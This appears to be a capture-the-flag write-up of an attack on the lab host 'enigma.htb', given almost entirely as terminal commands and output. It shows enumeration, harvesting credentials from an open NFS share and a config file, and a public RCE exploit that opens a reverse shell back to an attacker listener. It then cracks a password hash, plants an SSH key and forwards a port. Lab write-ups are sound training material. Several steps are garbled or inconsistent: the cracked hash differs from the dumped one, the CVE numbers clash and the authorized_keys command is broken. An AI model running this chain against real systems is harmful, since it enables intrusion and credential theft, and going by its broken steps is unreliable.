


```
gabriel@linux-mint:~$ nmap -sC -sV 10.129.239.191

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
|_pop3-capabilities: PIPELINING UIDL RESP-CODES CAPA SASL AUTH-RESP-CODE TOP STLS
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
111/tcp  open  rpcbind  2-4 (RPC #100000)
|_rpcinfo: ERROR: Script execution failed (use -d to debug)
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: more listed post-login have IDLE ENABLE Pre-login IMAP4rev1 LOGINDISABLEDA0001 STARTTLS OK capabilities SASL-IR LOGIN-REFERRALS LITERAL+ ID
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: more post-login have IDLE listed SASL-IR IMAP4rev1 Pre-login OK ENABLE capabilities AUTH=PLAINA0001 LOGIN-REFERRALS LITERAL+ ID
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp  open  ssl/pop3 Dovecot pop3d
|_pop3-capabilities: PIPELINING UIDL RESP-CODES CAPA SASL(PLAIN) USER TOP AUTH-RESP-CODE
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nfs      3-4 (RPC #100003)
```



```
gabriel@linux-mint:~$ echo '10.129.239.191 enigma.htb' | sudo tee -a /etc/hosts
```


```
gabriel@linux-mint:~$ ffuf -u http://enigma.htb/ -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -H 'Host: FUZZ.enigma.htb' -fs 154

mail001                 [Status: 200, Size: 5327, Words: 366, Lines: 97, Duration: 341ms]

```



```
gabriel@linux-mint:~$ echo '10.129.239.191 mail001.enigma.htb' | sudo tee -a /etc/hosts
```




```
gabriel@linux-mint:~$ showmount -e 10.129.239.191

Export list for 10.129.239.191:
/srv/nfs/onboarding *
```



```
gabriel@linux-mint:~$ sudo mkdir /mnt/new_back

gabriel@linux-mint:~$ sudo mount -t nfs -o nolock 10.129.239.191:/srv/nfs/onboarding /mnt/new_back

gabriel@linux-mint:~$ cd /mnt/new_back

gabriel@linux-mint:/mnt/new_back$ ls

New_Employee_Access.pdf

gabriel@linux-mint:/mnt/new_back$ pdftotext /mnt/new_back/New_Employee_Access.pdf -

Enigma Corp
IT Department - New Employee System Access

Employee:

Kevin Mitchell

Department:

Operations

Provisioned by:

IT Department

Date:

2024-03-01

Webmail Access
URL:

http://mail001.enigma.htb

Username:

kevin

Password:

Enigma2024!

Please change your password upon first login.
For support contact: it@enigma.htb
This document contains confidential internal information intended solely for the recipient.
Unauthorized access, disclosure, or distribution is strictly prohibited.
Generated automatically by Enigma Corp Identity Management System.
```



```
gabriel@linux-mint:~$ echo '10.129.239.191 support_001.enigma.htb' | sudo tee -a /etc/hosts
```

CVE-2026-27012

```
gabriel@linux-mint:~$ git clone https://github.com/b0ySie7e/OpenSTAManager-RCE-Exploit-CVE-2026-38751

gabriel@linux-mint:~$ cd OpenSTAManager-RCE-Exploit-CVE-2026-38751

gabriel@linux-mint:~$ cargo build --release

gabriel@linux-mint:~$ ./target/release/openstamanager-rce-exploit --url http://support_001.enigma.htb -U admin -P Ne3s4rtars78s --lhost 10.10.16.32 --lport 4444

www-data@enigma:~/html/openstamanager/modules/shell$ 
```



```
www-data@enigma:~/html/openstamanager$ cat config.inc.php

...
// Impostazioni di base per l'accesso al database
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
...
```

```
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openstamanager     |
| performance_schema |
+--------------------+

mysql> use openstamanager;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| ...                             |
| zz_users                        |
| ...                             |
+---------------------------------+
221 rows in set (0.00 sec)

mysql> select * from zz_users;

haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC 
```


```
gabriel@linux-mint:~$ echo '$2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu' > hash

gabriel@linux-mint:~/OpenSTAManager-RCE-Exploit-CVE-2026-38751$ hashcat -m 3200 hash /usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt

...
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends  
...
```

```
gabriel@linux-mint:~/OpenSTAManager-RCE-Exploit-CVE-2026-38751$ ssh haris@enigma.htb
haris@enigma.htb: Permission denied (publickey).
```


```
www-data@enigma:~/html/openstamanager$ su haris
Password: 

haris@enigma:~$ 
```


```
haris@enigma:~$ ssh-keygen
Generating public/private ed25519 key pair.
Enter file in which to save the key (/home/haris/.ssh/id_ed25519): 
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in /home/haris/.ssh/id_ed25519
Your public key has been saved in /home/haris/.ssh/id_ed25519.pub
The key fingerprint is:
SHA256:o3qUvY/t+0mGstczgPnd6irpYRiGaHfOD6GX6ooTBoA haris@enigma
The key's randomart image is:
+--[ED25519 256]--+
|.                |
|E                |
|.                |
|.  . .           |
|. o o =oSo       |
|.o . *o*+...     |
|..  ..O ++.+o.   |
|..   +.++*oo=..  |
|...o+. .==*==+   |
+----[SHA256]-----+
haris@enigma:~$ cat /home/haris/.ssh/id_ed25519.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF+nnLL4toUuXZz+tS/+CJ3fM9RKZVlwdpEvBX8IqAxq haris@enigma         ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF+nnLL4toUuXZz+tS/+CJ3fM9RKZVlwdpEvBX8IqAxq haris@enigma' >> ~/.ssh/authorized_keys
haris@enigma:~$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIF+nnLL4toUuXZz+tS/+CJ3fM9RKZVlwdpEvBX8IqAxq haris@enigma
haris@enigma:~$ cat .ssh/id_ed25519
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACBfp5yy+LaFLl2c/rUv/gid3zPUSmVZcHaRLwV/CKgMagAAAJAa4XUDGuF1
AwAAAAtzc2gtZWQyNTUxOQAAACBfp5yy+LaFLl2c/rUv/gid3zPUSmVZcHaRLwV/CKgMag
AAAED5vK32F48ZR/QLe3I5yz47xifiwUMVX4lG3PfOGrFRVl+nnLL4toUuXZz+tS/+CJ3f
M9RKZVlwdpEvBX8IqAxqAAAADGhhcmlzQGVuaWdtYQE=
-----END OPENSSH PRIVATE KEY-----
```

```
gabriel@linux-mint:~$ echo '-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACBfp5yy+LaFLl2c/rUv/gid3zPUSmVZcHaRLwV/CKgMagAAAJAa4XUDGuF1
AwAAAAtzc2gtZWQyNTUxOQAAACBfp5yy+LaFLl2c/rUv/gid3zPUSmVZcHaRLwV/CKgMag
AAAED5vK32F48ZR/QLe3I5yz47xifiwUMVX4lG3PfOGrFRVl+nnLL4toUuXZz+tS/+CJ3f
M9RKZVlwdpEvBX8IqAxqAAAADGhhcmlzQGVuaWdtYQE=
-----END OPENSSH PRIVATE KEY-----' > id_rsa
gabriel@linux-mint:~$ chmod 600 id_rsa 
gabriel@linux-mint:~$ ssh -i id_rsa haris@enigma.htb
Last login: Thu Dec 24 16:14:21 2026 from 10.10.16.32
haris@enigma:~$
```

```
haris@enigma:~$ ss -tlnp
State  Recv-Q Send-Q Local Address:Port  Peer Address:PortProcess
LISTEN 0      100        127.0.0.1:25         0.0.0.0:*          
LISTEN 0      70         127.0.0.1:33060      0.0.0.0:*          
LISTEN 0      64           0.0.0.0:38795      0.0.0.0:*          
LISTEN 0      4096   127.0.0.53%lo:53         0.0.0.0:*          
LISTEN 0      100          0.0.0.0:143        0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:22         0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:51215      0.0.0.0:*          
LISTEN 0      64           0.0.0.0:2049       0.0.0.0:*          
LISTEN 0      100          0.0.0.0:110        0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:111        0.0.0.0:*          
LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*          
LISTEN 0      511          0.0.0.0:80         0.0.0.0:*          
LISTEN 0      4096       127.0.0.1:1337       0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:33071      0.0.0.0:*          
LISTEN 0      4096      127.0.0.54:53         0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:43953      0.0.0.0:*          
LISTEN 0      100          0.0.0.0:995        0.0.0.0:*          
LISTEN 0      100          0.0.0.0:993        0.0.0.0:*          
LISTEN 0      4096         0.0.0.0:39909      0.0.0.0:*          
LISTEN 0      4096            [::]:42035         [::]:*          
LISTEN 0      100            [::1]:25            [::]:*          
LISTEN 0      4096            [::]:50763         [::]:*          
LISTEN 0      4096            [::]:60993         [::]:*          
LISTEN 0      100             [::]:143           [::]:*          
LISTEN 0      4096            [::]:45087         [::]:*          
LISTEN 0      4096            [::]:22            [::]:*          
LISTEN 0      64              [::]:2049          [::]:*          
LISTEN 0      100             [::]:110           [::]:*          
LISTEN 0      4096            [::]:111           [::]:*          
LISTEN 0      511             [::]:80            [::]:*          
LISTEN 0      64              [::]:37377         [::]:*          
LISTEN 0      100             [::]:995           [::]:*          
LISTEN 0      100             [::]:993           [::]:*
```


```
gabriel@linux-mint:~$ ssh -i id_rsa -L 8088:127.0.0.1:1337 haris@enigma.htb
```